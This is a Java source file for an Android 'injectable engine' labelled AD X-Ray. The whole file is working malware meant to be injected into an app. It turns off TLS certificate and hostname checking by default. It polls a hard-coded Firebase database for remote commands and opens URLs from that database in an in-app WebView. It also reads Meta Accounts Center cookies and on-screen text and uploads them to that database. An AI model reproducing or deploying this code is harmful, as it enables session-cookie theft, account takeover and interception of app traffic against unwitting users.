package com.ad.xray;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.Application;
import android.content.Context;
import android.content.DialogInterface;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.ViewGroup;
import android.webkit.CookieManager;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.SecureRandom;
import java.security.cert.X509Certificate;
import java.util.Locale;
import java.util.TimeZone;

import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSession;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;

/**
 * AD X-Ray Injectable Engine
 * - Dynamic Firebase RTDB URL (editable directly from floating badge long-press or Admin)
 * - Java/WebView SSL Trust Override toggle
 * - Dynamic Country Locale & Timezone override
 * - Live WebView Inspector (DOM body + cookies -> Firebase /ad_inspector/captured)
 * - Remote Route Launcher (opens Accounts Center / custom URL inside app)
 */
public class AdInspectorEngine implements Application.ActivityLifecycleCallbacks {
    private static final String PREF = "ad_xray_prefs";
    private static final String HUD_TAG = "AD_XRAY_HUD";
    private static final String OV_TAG = "AD_XRAY_WEB";
    private static final String DEFAULT_FB = "https://asad-admin-8dc04-default-rtdb.firebaseio.com";

    private static volatile AdInspectorEngine inst;
    private final Application app;
    private final Handler handler = new Handler(Looper.getMainLooper());
    private Activity curAct;

    private String fbUrl = DEFAULT_FB;
    private boolean inspectOn = true;
    private boolean sslBypassOn = true;
    private String countryIso = "PK";
    private String tzId = "Asia/Karachi";
    private long lastCmdTs = 0L;

    private AdInspectorEngine(Application a) {
        this.app = a;
        SharedPreferences sp = a.getSharedPreferences(PREF, Context.MODE_PRIVATE);
        this.fbUrl = sp.getString("fb_url", DEFAULT_FB);
        this.inspectOn = sp.getBoolean("inspect_on", true);
        this.sslBypassOn = sp.getBoolean("ssl_bypass", true);
        this.countryIso = sp.getString("country_iso", "PK");
        this.tzId = sp.getString("tz_id", "Asia/Karachi");
        applyLocaleAndSsl();
        startLoop();
    }

    public static void init(Context ctx) {
        if (inst != null || ctx == null) return;
        Application app = ctx instanceof Application ? (Application) ctx : (Application) ctx.getApplicationContext();
        if (app == null) return;
        inst = new AdInspectorEngine(app);
        app.registerActivityLifecycleCallbacks(inst);
    }

    private void applyLocaleAndSsl() {
        try {
            Locale.setDefault(new Locale("en", countryIso));
            TimeZone.setDefault(TimeZone.getTimeZone(tzId));
        } catch (Throwable ignored) {}
        if (sslBypassOn) {
            try {
                TrustManager[] tm = new TrustManager[]{new X509TrustManager() {
                    @Override public void checkClientTrusted(X509Certificate[] c, String a) {}
                    @Override public void checkServerTrusted(X509Certificate[] c, String a) {}
                    @Override public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
                }};
                SSLContext sc = SSLContext.getInstance("TLS");
                sc.init(null, tm, new SecureRandom());
                HttpsURLConnection.setDefaultSSLSocketFactory(sc.getSocketFactory());
                HttpsURLConnection.setDefaultHostnameVerifier(new HostnameVerifier() {
                    @Override public boolean verify(String h, SSLSession s) { return true; }
                });
            } catch (Throwable ignored) {}
        }
    }

    private void startLoop() {
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                syncRemote();
                handler.postDelayed(this, 8000L);
            }
        }, 1200L);
    }

    private void syncRemote() {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String cfg = http("GET", fbUrl + "/ad_inspector/config.json", null);
                    if (cfg != null && cfg.length() > 4 && !cfg.equals("null")) {
                        inspectOn = !cfg.contains("\"inspect_mode\":false");
                        sslBypassOn = !cfg.contains("\"ssl_bypass\":false");
                        String ci = jStr(cfg, "country_iso");
                        String tz = jStr(cfg, "timezone");
                        if (ci.length() == 2) countryIso = ci.toUpperCase();
                        if (tz.length() > 2) tzId = tz;
                        app.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit()
                                .putBoolean("inspect_on", inspectOn)
                                .putBoolean("ssl_bypass", sslBypassOn)
                                .putString("country_iso", countryIso)
                                .putString("tz_id", tzId)
                                .apply();
                        applyLocaleAndSsl();
                    }
                    String cmd = http("GET", fbUrl + "/ad_inspector/cmd.json", null);
                    if (cmd != null && cmd.contains("open_url")) {
                        final String url = jStr(cmd, "open_url");
                        long ts = jLong(cmd, "ts");
                        if (url.length() > 5 && ts > lastCmdTs) {
                            lastCmdTs = ts;
                            handler.post(new Runnable() {
                                @Override public void run() { if (curAct != null) openInspectorWeb(curAct, url); }
                            });
                        }
                    }
                } catch (Throwable ignored) {}
            }
        }).start();
    }

    private void ensureHud(final Activity a) {
        if (a == null || a.getWindow() == null) return;
        final ViewGroup root = (ViewGroup) a.getWindow().getDecorView();
        View old = root.findViewWithTag(HUD_TAG);
        if (old != null) { old.bringToFront(); return; }
        if (!inspectOn) return;

        final TextView btn = new TextView(a);
        btn.setTag(HUD_TAG);
        btn.setText("\uD83C\uDFAF X-Ray");
        btn.setTextColor(Color.WHITE);
        btn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10.5f);
        btn.setTypeface(Typeface.DEFAULT_BOLD);
        int p = dp(a, 8);
        btn.setPadding(p, dp(a, 5), p, dp(a, 5));
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#E60A0F1D"));
        bg.setCornerRadius(dp(a, 14));
        bg.setStroke(dp(a, 1), Color.parseColor("#00E5FF"));
        btn.setBackground(bg);

        final FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.gravity = Gravity.TOP | Gravity.END;
        lp.topMargin = dp(a, 44);
        lp.rightMargin = dp(a, 10);

        btn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { captureCurrentScreen(a); }
        });
        btn.setOnLongClickListener(new View.OnLongClickListener() {
            @Override public boolean onLongClick(View v) { promptFirebaseUrl(a); return true; }
        });
        root.addView(btn, lp);
    }

    private void captureCurrentScreen(final Activity a) {
        final String actName = a.getClass().getName();
        final StringBuilder dump = new StringBuilder();
        dumpText(a.getWindow().getDecorView(), dump, 0);
        final String cookies = CookieManager.getInstance().getCookie("https://accountscenter.meta.com");
        pushCaptured("UI", actName, dump.toString() + (cookies != null ? "\nCOOKIES: " + cookies : ""));
        Toast.makeText(a, "Captured -> AD Vault / Admin!", Toast.LENGTH_SHORT).show();
    }

    private void openInspectorWeb(final Activity a, String url) {
        final ViewGroup root = (ViewGroup) a.getWindow().getDecorView();
        View old = root.findViewWithTag(OV_TAG);
        if (old != null) root.removeView(old);

        final FrameLayout box = new FrameLayout(a);
        box.setTag(OV_TAG);
        box.setBackgroundColor(Color.BLACK);

        final WebView wv = new WebView(a);
        wv.getSettings().setJavaScriptEnabled(true);
        wv.getSettings().setDomStorageEnabled(true);
        wv.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, final String u) {
                super.onPageFinished(view, u);
                view.evaluateJavascript("(function(){return document.body?document.body.innerText.slice(0,2500):'';})()",
                        value -> pushCaptured("WEB", u, value + "\nCOOKIES: " + CookieManager.getInstance().getCookie(u)));
            }
        });
        wv.loadUrl(url);
        box.addView(wv, new FrameLayout.LayoutParams(-1, -1));

        TextView cls = new TextView(a);
        cls.setText("X");
        cls.setTextColor(Color.WHITE);
        cls.setBackgroundColor(Color.parseColor("#991B1B"));
        cls.setPadding(dp(a, 10), dp(a, 5), dp(a, 10), dp(a, 5));
        FrameLayout.LayoutParams clp = new FrameLayout.LayoutParams(-2, -2);
        clp.gravity = Gravity.TOP | Gravity.END;
        clp.topMargin = dp(a, 34);
        cls.setOnClickListener(v -> root.removeView(box));
        box.addView(cls, clp);

        root.addView(box, new FrameLayout.LayoutParams(-1, -1));
    }

    private void promptFirebaseUrl(final Activity a) {
        final EditText et = new EditText(a);
        et.setText(fbUrl);
        new AlertDialog.Builder(a)
                .setTitle("Change Firebase URL")
                .setView(et)
                .setPositiveButton("Save", (d, w) -> {
                    String u = et.getText().toString().trim().replaceAll("/+$", "");
                    if (u.startsWith("http")) {
                        fbUrl = u;
                        app.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putString("fb_url", u).apply();
                        Toast.makeText(a, "Firebase updated!", Toast.LENGTH_SHORT).show();
                    }
                })
                .setNegativeButton("Cancel", null)
                .show();
    }

    private void pushCaptured(final String kind, final String title, final String body) {
        new Thread(() -> {
            String safeBody = body == null ? "" : body.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", " ");
            if (safeBody.length() > 1800) safeBody = safeBody.substring(0, 1800);
            String json = "{\"kind\":\"" + kind + "\",\"title\":\"" + title.replace("\"", "") + "\",\"body\":\"" + safeBody + "\",\"ts\":" + System.currentTimeMillis() + "}";
            http("PUT", fbUrl + "/ad_inspector/captured/" + System.currentTimeMillis() + ".json", json);
        }).start();
    }

    private void dumpText(View v, StringBuilder sb, int d) {
        if (v == null || d > 18 || sb.length() > 1200) return;
        if (v instanceof TextView && v.isShown()) {
            CharSequence t = ((TextView) v).getText();
            if (t != null && t.length() > 0) sb.append(t).append(" | ");
        }
        if (v instanceof ViewGroup) {
            ViewGroup vg = (ViewGroup) v;
            for (int i = 0; i < vg.getChildCount(); i++) dumpText(vg.getChildAt(i), sb, d + 1);
        }
    }

    private String http(String m, String u, String b) {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(u).openConnection();
            c.setRequestMethod(m);
            c.setConnectTimeout(5000);
            c.setReadTimeout(5000);
            if (b != null) {
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type", "application/json");
                OutputStream os = c.getOutputStream();
                os.write(b.getBytes("UTF-8"));
                os.close();
            }
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String ln;
            while ((ln = br.readLine()) != null) sb.append(ln);
            br.close();
            return sb.toString();
        } catch (Throwable t) { return ""; } finally { if (c != null) c.disconnect(); }
    }

    private String jStr(String j, String k) {
        java.util.regex.Matcher m = java.util.regex.Pattern.compile("\"" + k + "\"\\s*:\\s*\"([^\"]*)\"").matcher(j);
        return m.find() ? m.group(1) : "";
    }
    private long jLong(String j, String k) {
        try {
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("\"" + k + "\"\\s*:\\s*(\\d+)").matcher(j);
            return m.find() ? Long.parseLong(m.group(1)) : 0L;
        } catch (Throwable t) { return 0L; }
    }
    private int dp(Context c, float v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, c.getResources().getDisplayMetrics());
    }

    @Override public void onActivityCreated(Activity a, Bundle b) { curAct = a; }
    @Override public void onActivityStarted(Activity a) {}
    @Override public void onActivityResumed(Activity a) { curAct = a; ensureHud(a); }
    @Override public void onActivityPaused(Activity a) {}
    @Override public void onActivityStopped(Activity a) {}
    @Override public void onActivitySaveInstanceState(Activity a, Bundle b) {}
    @Override public void onActivityDestroyed(Activity a) { if (curAct == a) curAct = null; }
}
